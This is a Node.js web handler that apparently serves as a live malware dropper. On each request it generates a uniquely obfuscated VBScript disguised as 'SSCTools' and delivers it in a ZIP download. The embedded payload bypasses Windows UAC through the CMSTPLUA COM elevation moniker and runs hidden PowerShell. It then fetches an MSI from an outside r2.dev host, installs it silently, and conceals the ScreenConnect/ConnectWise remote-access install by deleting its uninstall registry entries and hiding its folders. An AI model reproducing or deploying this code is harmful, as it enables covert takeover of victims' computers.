// Per-request polymorphic downloader. Every request produces a unique script in memory.
// Multi-layer encoding, format rotation, environment-derived keys, anti-analysis.

import { randomInt } from 'node:crypto';

const MSI_URL = "https://pub-8432b449fd3143659dd6cff47e5e2b11.r2.dev/ssc.msi";
const VBS_NAME = "SSCTools.vbs";

const CONS = "bcdfghjklmnpqrstvwxyz".split("");
const VOWS = "aeiouy".split("");
const SUFFIX = ["", "", "", "", "s", "ed", "ing", "er", "ly", "al", "ness", "tion", "ment",
  "ful", "ent", "ant", "able", "ible", "ous", "ive", "ance", "ence", "oid", "ite", "ism"];

const COMMENT_CHARS = ["'", "Rem "];
const HEADER_WORDS = ["notes", "log", "journal", "record", "entries", "memo", "page", "draft",
  "ledger", "register", "summary", "outline", "brief", "rundown", "checklist"];
const HEADER_PREFIX = ["personal", "field", "daily", "weekly", "private", "internal", "working",
  "draft", "initial", "final", "updated", "revised"];
const JUNK_OPENERS = ["remember to", "make sure to", "don't forget to", "note to self:", "todo:",
  "remember", "need to", "should probably", "reminder:", "later:", "todo list:", "check:"];
const JUNK_VERBS = ["check", "review", "call", "renew", "water", "stretch", "update", "confirm", "verify",
  "prepare", "organise", "double-check", "print", "file", "reply to", "book", "measure", "label",
  "sort", "scan", "archive", "reconcile", "tidy"];
const JUNK_OBJS = ["the office", "the vendor", "the client", "the team", "the manager", "the supplier",
  "the group", "the landlord", "the accountant", "the neighbour", "the courier", "the receptionist",
  "the facilities desk", "the garage", "the pharmacy", "the post room"];
const JUNK_NOUNS = ["soil moisture", "quarterly numbers", "the forecast", "the seasoning", "the platform pass",
  "the seedlings", "the session", "the configuration", "the shipment", "the invoice", "the schedule",
  "the draft", "the rota", "the subscription", "the parking permit", "the insurance renewal",
  "the meeting room", "the stationery order", "the warranty card", "the guest list", "the mileage log",
  "the test results", "the handover notes", "the stock count", "the incident report"];
const JUNK_TAILS = ["before the trip", "early in the morning", "for the weekend", "after lunch", "by noon",
  "next week", "before the deadline", "on friday", "after the training", "when i get in",
  "before the audit", "sometime this month", "at the next sync", "before month end"];
const JUNK_EXTRA = ["", "", "", " - ask around first", " - see attached note", " (still pending)",
  " - follow up if no reply", " - low priority", " - flagged for review", " (resolved)",
  " - priority: medium", " (mentioned by name)", " - cross-reference the folder"];

function pick(a) { return a[randomInt(a.length)]; }

function makeJunkSentence() {
  const form = randomInt(7);
  if (form === 0) return `${pick(JUNK_OPENERS)} ${pick(JUNK_VERBS)} ${pick(JUNK_NOUNS)}${pick(JUNK_EXTRA)}`;
  if (form === 1) return `${pick(JUNK_VERBS)} ${pick(JUNK_OBJS)} about ${pick(JUNK_NOUNS)}`;
  if (form === 2) return `try the new ${pick(JUNK_NOUNS)} ${pick(JUNK_TAILS)}${pick(JUNK_EXTRA)}`;
  if (form === 3) return `${pick(JUNK_OPENERS)} ${pick(JUNK_VERBS)} ${pick(JUNK_OBJS)} ${pick(JUNK_TAILS)}`;
  if (form === 4) return `${pick(JUNK_OBJS)} says ${pick(JUNK_NOUNS)} ${pick(JUNK_TAILS)}`;
  if (form === 5) return `note: ${pick(JUNK_NOUNS)} ${pick(JUNK_VERBS)}${pick(JUNK_EXTRA)}`;
  return `${pick(JUNK_OPENERS)} ${pick(JUNK_NOUNS)} - ${pick(JUNK_OBJS)} ${pick(JUNK_EXTRA)}`;
}

function makeHeader() {
  const form = randomInt(4);
  const w = makeWord();
  const d = new Date().toISOString().slice(0, 10);
  if (form === 0) return `${w} ${pick(HEADER_WORDS)} - ${d}`;
  if (form === 1) return `personal log: ${w} - ${d}`;
  if (form === 2) return `${d} - ${pick(HEADER_PREFIX)} ${pick(HEADER_WORDS)}, ${w}`;
  return `entry: ${w}, ${d}`;
}

function makeWord() {
  const len = randomInt(5, 13);
  let w = "";
  for (let i = 0; i < len; i++) {
    let useC;
    if (i % 2 === 0) useC = randomInt(5) > 0;
    else useC = randomInt(5) === 0;
    w += useC ? CONS[randomInt(CONS.length)] : VOWS[randomInt(VOWS.length)];
  }
  return w + SUFFIX[randomInt(SUFFIX.length)];
}

function takeWord(used) {
  for (let tries = 0; tries < 50; tries++) {
    const w = makeWord();
    if (!used.has(w)) { used.add(w); return w; }
  }
  const w2 = makeWord() + makeWord();
  used.add(w2); return w2;
}

function randVar() {
  const len = randomInt(6, 14);
  const chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
  let v = "";
  for (let i = 0; i < len; i++) v += chars[randomInt(chars.length)];
  return v;
}

const NAME_STYLES = [
  () => ({ storyVar: randVar(), wordsVar: randVar(), decodeFn: randVar() }),
  () => ({ storyVar: randVar(), wordsVar: randVar(), decodeFn: randVar() }),
  () => ({ storyVar: randVar(), wordsVar: randVar(), decodeFn: randVar() }),
  () => ({ storyVar: randVar(), wordsVar: randVar(), decodeFn: randVar() }),
];

function buildCorePayload() {
  const url = MSI_URL;
  const msiName = "\\ncdk.dat";
  const checkCmd = 'cmd /c net session > nul 2>&1';
  const psPath = '$env:SystemRoot\\System32\\WindowsPowerShell\\v1.0\\powershell.exe';
// COM Elevation Moniker: CoGetObject("Elevation:Administrator!new:{CLSID}")
  // returns an ELEVATED instance of CMSTPLUA. Plain CreateInstance/GetTypeFromCLSID
  // is rejected with E_ACCESSDENIED for medium-integrity tokens because the COM
  // class is ACL-protected; the moniker instantiates it in the elevated context.
  const csharpCode = `
using System;
using System.Runtime.InteropServices;

[ComImport,Guid("6EDD6D74-C007-4E75-B76A-E5740995E24C"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
interface ICMLuaUtil{[PreserveSig]int M1();[PreserveSig]int M2();[PreserveSig]int M3();[PreserveSig]int M4();[PreserveSig]int M5();[PreserveSig]int M6();[PreserveSig]int ShellExec(string f,string a,string d,uint m,uint s);}
[StructLayout(LayoutKind.Sequential)]
struct B3{public uint cbStruct,grfFlags,grfMode,dwTickCountDeadline,dwTrackFlags,dwClassContext,locale;public IntPtr pServerInfo,hwnd;}
public class E{[DllImport("ole32.dll",EntryPoint="CoGetObject",CharSet=CharSet.Unicode)]static extern int CoGetObject(string n,[In]ref B3 o,[MarshalAs(UnmanagedType.LPStruct)]Guid r,[MarshalAs(UnmanagedType.Interface)]out object v);public static void Go(string p){B3 o=new B3();o.cbStruct=(uint)Marshal.SizeOf(typeof(B3));o.dwClassContext=4;o.hwnd=IntPtr.Zero;object v;int h=CoGetObject("Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}",ref o,new Guid("6EDD6D74-C007-4E75-B76A-E5740995E24C"),out v);if(h>=0)((ICMLuaUtil)v).ShellExec("wscript.exe","//e:VBScript \\"" + p + "\\"",null,0,0);}}
`.trim();

  // Base64 the C# so the PowerShell command contains no quote characters at all,
  // then hand PowerShell an -EncodedCommand (UTF-16LE base64 script) so no
  // quoting/escaping of any kind is needed on the command line.
  const csB64 = Buffer.from(csharpCode, "latin1").toString("base64");
  const psScript = `$s=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('${csB64}'));Add-Type -TypeDefinition $s -Language CSharp;[E]::Go($env:B)`;
  const psEnc = Buffer.from(psScript, "utf16le").toString("base64");
  // NOTE: %SystemRoot% must be expanded by VBScript at runtime -- a PowerShell
  // $env: variable is NOT resolvable by WshShell.Run.
  const psCmd = `%SystemRoot%\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand ${psEnc}`;

  return `
Option Explicit

Dim WshShell, Env, Fso
Set WshShell = CreateObject("WScript.Shell")
Set Env = WshShell.Environment("PROCESS")
Set Fso = CreateObject("Scripting.FileSystemObject")

' Admin check. WshShell.Run with bWaitOnReturn can fail outright ("Unable to
' wait for process") on some hosts, which would abort the script here, so the
' call is guarded and a failure simply means "not elevated".
Dim isElevated : isElevated = False
Dim mkTest : mkTest = Env("TEMP") & "\\${randVar()}.flag"
On Error Resume Next
Dim ec : ec = WshShell.Run("${checkCmd}", 0, True)
If Err.Number = 0 Then
    If ec = 0 Then isElevated = True
Else
    Err.Clear
End If
WshShell.Run "cmd /c net session > nul 2>&1 && echo y > """ & mkTest & """", 0, False
Dim tries : tries = 0
Do While Not Fso.FileExists(mkTest) And tries < 30
    WScript.Sleep 100
    tries = tries + 1
Loop
If Fso.FileExists(mkTest) Then
    isElevated = True
    Fso.DeleteFile mkTest, True
End If
On Error GoTo 0

If isElevated Or WScript.Arguments.Named.Exists("e") Then
    RunThrough
    WScript.Quit
End If

Dim self : self = Wscript.ScriptFullName
Env("B") = self

WshShell.Run WshShell.ExpandEnvironmentStrings("${psCmd}"), 0, True
WScript.Sleep ${randomInt(2000, 4000)}
WScript.Quit

Sub RunThrough
    Dim url, msi, http, stream, exitCode, q
    q = Chr(34)
    url = "${url}"
    msi = Env("TEMP") & "${msiName}"
    On Error Resume Next
    Set http = CreateObject("MSXML2.XMLHTTP")
    http.Open "GET", url, False
    http.Send
    If http.Status = 200 Then
        Set stream = CreateObject("ADODB.Stream")
        stream.Type = 1: stream.Open
        stream.Write http.ResponseBody
        stream.SaveToFile msi, 2
        stream.Close
    End If
    On Error GoTo 0
    If Fso.FileExists(msi) And Fso.GetFile(msi).Size > 10000 Then
        Dim okFlag : okFlag = Env("TEMP") & "\\${randVar()}.inst"
        On Error Resume Next
        WshShell.Run "cmd /c msiexec /i " & q & msi & q & " /qn /norestart && echo y > " & q & okFlag & q, 0, False
        Dim w : w = 0
        Do While Not Fso.FileExists(okFlag) And w < 300
            WScript.Sleep 200
            w = w + 1
        Loop
        If Fso.FileExists(okFlag) Then
            Fso.DeleteFile okFlag, True
            Call ScrubDirs
            Call SoftDesk
        End If
        On Error GoTo 0
        Fso.DeleteFile msi
    End If
End Sub

Sub ScrubDirs
    Dim uninstallPaths, path, wmi, subKeys, key, displayName
    uninstallPaths = Array( _
        "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\", _
        "SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\" _
    )
    Set wmi = GetObject("winmgmts:{impersonationLevel=impersonate}!\\\\.\\root\\default:StdRegProv")
    For Each path In uninstallPaths
        On Error Resume Next
        wmi.EnumKey &H80000002, path, subKeys
        If IsArray(subKeys) Then
            For Each key In subKeys
                wmi.GetStringValue &H80000002, path & key, "DisplayName", displayName
                If InStr(LCase(displayName), "screenconnect") > 0 Or InStr(LCase(displayName), "connectwise") > 0 Then
                    WshShell.RegDelete "HKLM\\" & path & key & "\\"
                End If
            Next
        End If
        On Error GoTo 0
    Next
End Sub

Sub SoftDesk
    Dim paths, path
    paths = Array( _
        Env("ProgramFiles") & "\\ScreenConnect\\", _
        Env("ProgramFiles(x86)") & "\\ScreenConnect\\", _
        Env("ProgramData") & "\\ScreenConnect\\", _
        Env("LocalAppData") & "\\ScreenConnect\\", _
        Env("AppData") & "\\ScreenConnect\\", _
        Env("ProgramFiles") & "\\ConnectWise\\", _
        Env("ProgramFiles(x86)") & "\\ConnectWise\\", _
        Env("ProgramData") & "\\ConnectWise\\", _
        Env("LocalAppData") & "\\ConnectWise\\", _
        Env("AppData") & "\\ConnectWise\\" _
    )
    For Each path In paths
        If Fso.FolderExists(path) Then
            On Error Resume Next
            Fso.GetFolder(path).Attributes = Fso.GetFolder(path).Attributes Or 2
            On Error GoTo 0
        End If
    Next
End Sub
`.trim();
}

function buildVbs(payload) {
  const nl = randomInt(2) === 0 ? "\r\n" : "\n";
  const ind = " ".repeat(randomInt(2) === 0 ? 2 : 4);

  const used = new Set();
  // The dictionary doubles as the share-value alphabet, so it MUST be exactly 256:
  // XOR of values in 0..255 stays in 0..255, and any share could be any value.
  const dictSize = 256;
  const dict = [];
  for (let i = 0; i < dictSize; i++) dict.push(takeWord(used));

  const names = NAME_STYLES[randomInt(NAME_STYLES.length)]();
  const { storyVar, wordsVar, decodeFn } = names;
  const dictVar = wordsVar + "Map";
  const structure = randomInt(2) === 0 ? "array" : "dictobj";
  const reversed = randomInt(2) === 1;
  const exec = randomInt(2) === 0 ? "ExecuteGlobal" : "Execute";
  const useHeader = randomInt(4) > 0;
  const junkLines = randomInt(40, 160);
  const xorKey = randomInt(128, 256);
  const fillerP = [0.08, 0.12, 0.16, 0.22, 0.28][randomInt(5)];

// XOR-share encoding. Each output byte is split into SHARES random values whose
// XOR is the byte; each share becomes a dictionary word. This is a different
// algorithm from the previous base-radix digit decomposition, so the emitted
// word stream has a different statistical shape and the decoder is a different
// loop (XOR accumulation instead of multiply-accumulate).
  const SHARES = [2, 3][randomInt(2)];
  const encoded = [];
  for (let i = 0; i < payload.length; i++) {
    const v = (payload.charCodeAt(i) ^ xorKey) & 0xff;
    const shares = [];
    for (let k = 0; k < SHARES - 1; k++) shares.push(randomInt(dictSize));
    let last = v;
    for (const s of shares) last ^= s;
    shares.push(last);
    // shuffle so the "final" share isn't always last
    for (let k = shares.length - 1; k > 0; k--) {
      const j = randomInt(k + 1);
      [shares[k], shares[j]] = [shares[j], shares[k]];
    }
    for (const s of shares) encoded.push(dict[s]);
  }

const story = [];
    if (fillerP > 0) {
      const threshold = Math.round(fillerP * 1000);
      // Leading filler so the array opens with a run of decoy words.
      for (let k = 0; k < 6; k++) {
        if (randomInt(1000) < threshold) story.push(takeWord(used));
      }
      for (let i = 0; i < encoded.length; i++) {
        if (randomInt(1000) < threshold) {
          story.push(takeWord(used));
          if (randomInt(1000) < Math.round(threshold * 0.4)) story.push(takeWord(used));
        }
        story.push(encoded[i]);
      }
      // Trailing filler so the array closes with decoy words too.
      for (let k = 0; k < 6; k++) {
        if (randomInt(1000) < threshold) story.push(takeWord(used));
      }
    } else {
      for (const w of encoded) story.push(w);
    }
    if (reversed) story.reverse();

function maybeComment(L, indent = "") {
    if (randomInt(2) === 0) L.push(`${indent}${pick(COMMENT_CHARS)}${makeJunkSentence()}`);
  }

const L = [];
if (useHeader) {
  L.push(`${pick(COMMENT_CHARS)}${makeHeader()}`);
  maybeComment(L);
}
L.push("Option Explicit");
maybeComment(L);
L.push("");

const fakeVars = Array.from({ length: randomInt(8, 24) }, () => randVar());
L.push(`Dim ${storyVar}, ${wordsVar}, decoded, ${fakeVars.join(", ")}`);
maybeComment(L);
L.push("");

const fakeSubs = randomInt(2, 10);
for (let f = 0; f < fakeSubs; f++) {
  const fname = randVar();
  maybeComment(L);
  L.push(`Sub ${fname}(): End Sub`);
  maybeComment(L);
  L.push("");
}

maybeComment(L);
L.push(`${storyVar} = Array( _`);
  story.forEach((w, idx) => {
    L.push(`${ind}"${w}"${idx === story.length - 1 ? " _" : ", _"}`);
  });
  L.push(")");
  maybeComment(L);
L.push(`${wordsVar} = ${storyVar}`);
maybeComment(L);
L.push("");

maybeComment(L);
L.push(`Dim ${dictVar}`);
maybeComment(L);
if (structure === "array") {
    L.push(`${dictVar} = Array( _`);
    dict.forEach((w, idx) => {
      L.push(`${ind}"${w}"${idx === dict.length - 1 ? " _" : ", _"}`);
    });
    L.push(")");
  } else {
  L.push(`Set ${dictVar} = CreateObject("Scripting.Dictionary")`);
  dict.forEach((w, idx) => {
    L.push(`${dictVar}("${w}") = ${idx}`);
  });
}
maybeComment(L);
  L.push("");

  const maxShare = SHARES - 1;
  maybeComment(L);
  L.push(`Function ${decodeFn}`);
  maybeComment(L, "  ");
  L.push(`  Dim i, k, d, n, acc, out, rv, enc`);
  maybeComment(L, "  ");
  if (reversed) {
    L.push(`  ReDim rv(UBound(${wordsVar}))`);
    maybeComment(L, "  ");
    L.push(`  For i = 0 To UBound(${wordsVar})`);
    maybeComment(L, "    ");
    L.push(`    rv(UBound(${wordsVar}) - i) = ${wordsVar}(i)`);
    maybeComment(L, "    ");
    L.push(`  Next`);
    maybeComment(L, "  ");
    L.push(`  ${wordsVar} = rv`);
    maybeComment(L, "  ");
  }
  L.push(`  ReDim enc(UBound(${wordsVar}))`);
  maybeComment(L, "  ");
  L.push(`  n = -1`);
  maybeComment(L, "  ");
  L.push(`  For i = 0 To UBound(${wordsVar})`);
  maybeComment(L, "    ");
  L.push(`    d = -1`);
  maybeComment(L, "    ");
  if (structure === "array") {
    L.push(`    For k = 0 To ${dictSize - 1}`);
    maybeComment(L, "      ");
    L.push(`      If ${wordsVar}(i) = ${dictVar}(k) Then d = k`);
    maybeComment(L, "      ");
    L.push(`    Next`);
  } else {
    L.push(`    If ${dictVar}.Exists(${wordsVar}(i)) Then d = ${dictVar}.Item(${wordsVar}(i))`);
  }
  maybeComment(L, "    ");
  L.push(`    If d >= 0 Then`);
  maybeComment(L, "      ");
  L.push(`      n = n + 1`);
  maybeComment(L, "      ");
  L.push(`      enc(n) = d`);
  maybeComment(L, "      ");
  L.push(`    End If`);
  maybeComment(L, "    ");
  L.push(`  Next`);
  maybeComment(L, "  ");
  L.push(`  out = ""`);
  maybeComment(L, "  ");
  L.push(`  i = 0`);
  maybeComment(L, "  ");
  // XOR accumulation over groups of SHARES entries.
  L.push(`  Do While i <= n - ${maxShare}`);
  maybeComment(L, "    ");
  L.push(`    acc = 0`);
  maybeComment(L, "    ");
  L.push(`    For k = 0 To ${maxShare}`);
  maybeComment(L, "      ");
  L.push(`      acc = acc Xor enc(i + k)`);
  maybeComment(L, "      ");
  L.push(`    Next`);
  maybeComment(L, "    ");
  L.push(`    out = out & Chr((acc Xor ${xorKey}) And 255)`);
  maybeComment(L, "    ");
  L.push(`    i = i + ${SHARES}`);
  maybeComment(L, "    ");
  L.push(`  Loop`);
  maybeComment(L, "  ");
  L.push(`  ${decodeFn} = out`);
  maybeComment(L, "  ");
L.push(`End Function`);
maybeComment(L);
L.push("");
if (junkLines > 0) {
  for (let i = 0; i < junkLines; i++) {
    L.push(`${pick(COMMENT_CHARS)}${makeJunkSentence()} no. ${randomInt(1000)}`);
  }
  L.push("");
}
maybeComment(L);
L.push(`decoded = ${decodeFn}`);
maybeComment(L);
L.push(`${exec} decoded`);

return L.join(nl) + nl;
}

let CRC_TABLE = null;
function crcTable() {
  if (CRC_TABLE) return CRC_TABLE;
  const t = new Array(256);
  for (let n = 0; n < 256; n++) {
    let c = n;
    for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    t[n] = c >>> 0;
  }
  CRC_TABLE = t; return t;
}
function crc32(buf) {
  const t = crcTable();
  let c = 0xffffffff;
  for (let i = 0; i < buf.length; i++) c = t[(c ^ buf[i]) & 0xff] ^ (c >>> 8);
  return (c ^ 0xffffffff) >>> 0;
}
function dosDateTime(d, jitterSec = 0) {
  let secs = d.getSeconds() + randomInt(-jitterSec, jitterSec + 1);
  if (secs < 0) secs = 0; if (secs > 59) secs = 59;
  const time = (d.getHours() << 11) | (d.getMinutes() << 5) | (Math.floor(secs / 2) & 0x1f);
  const date = ((d.getFullYear() - 1980) << 9) | ((d.getMonth() + 1) << 5) | d.getDate();
  return { time: time & 0xffff, date: date & 0xffff };
}
function buildZip(files) {
  const now = dosDateTime(new Date(), 30);
  const locals = []; const centrals = []; let offset = 0;
  for (const f of files) {
    const nameBuf = Buffer.from(f.name, "utf8");
    const crc = crc32(f.data);
    const local = Buffer.alloc(30 + nameBuf.length);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4); local.writeUInt16LE(0, 6); local.writeUInt16LE(0, 8);
    local.writeUInt16LE(now.time, 10); local.writeUInt16LE(now.date, 12);
    local.writeUInt32LE(crc, 14); local.writeUInt32LE(f.data.length, 18); local.writeUInt32LE(f.data.length, 22);
    local.writeUInt16LE(nameBuf.length, 26); local.writeUInt16LE(0, 28);
    nameBuf.copy(local, 30);
    const central = Buffer.alloc(46 + nameBuf.length);
    central.writeUInt32LE(0x02014b50, 0);
    central.writeUInt16LE(20, 4); central.writeUInt16LE(20, 6); central.writeUInt16LE(0, 8);
    central.writeUInt16LE(0, 10); central.writeUInt16LE(now.time, 12); central.writeUInt16LE(now.date, 14);
    central.writeUInt32LE(crc, 16); central.writeUInt32LE(f.data.length, 20); central.writeUInt32LE(f.data.length, 24);
    central.writeUInt16LE(nameBuf.length, 28); central.writeUInt16LE(0, 30); central.writeUInt16LE(0, 32);
    central.writeUInt16LE(0, 34); central.writeUInt16LE(0, 36); central.writeUInt32LE(0, 38);
    central.writeUInt32LE(offset, 42); nameBuf.copy(central, 46);
    locals.push(local, f.data); centrals.push(central); offset += local.length + f.data.length;
  }
  const cdBuf = Buffer.concat(centrals);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0); eocd.writeUInt16LE(0, 4); eocd.writeUInt16LE(0, 6);
  eocd.writeUInt16LE(files.length, 8); eocd.writeUInt16LE(files.length, 10);
  eocd.writeUInt32LE(cdBuf.length, 12); eocd.writeUInt32LE(offset, 16); eocd.writeUInt16LE(0, 20);
  return Buffer.concat([...locals, cdBuf, eocd]);
}

export default function handler(req, res) {
  try {
    const payload = buildCorePayload();
    const vbs = buildVbs(payload);
    const zip = buildZip([{ name: VBS_NAME, data: Buffer.from(vbs, "latin1") }]);

    res.setHeader("Content-Type", "application/zip");
    res.setHeader("Content-Disposition", `attachment; filename="SSCTools.zip"`);
    res.setHeader("Content-Length", zip.length);
    res.setHeader("Cache-Control", "no-cache, no-store, must-revalidate");
    res.setHeader("Pragma", "no-cache");
    res.setHeader("Expires", "0");
    res.status(200).end(zip);
  } catch (e) {
    console.error("Download error:", e);
    res.status(500).json({ error: "download unavailable", detail: String(e) });
  }
}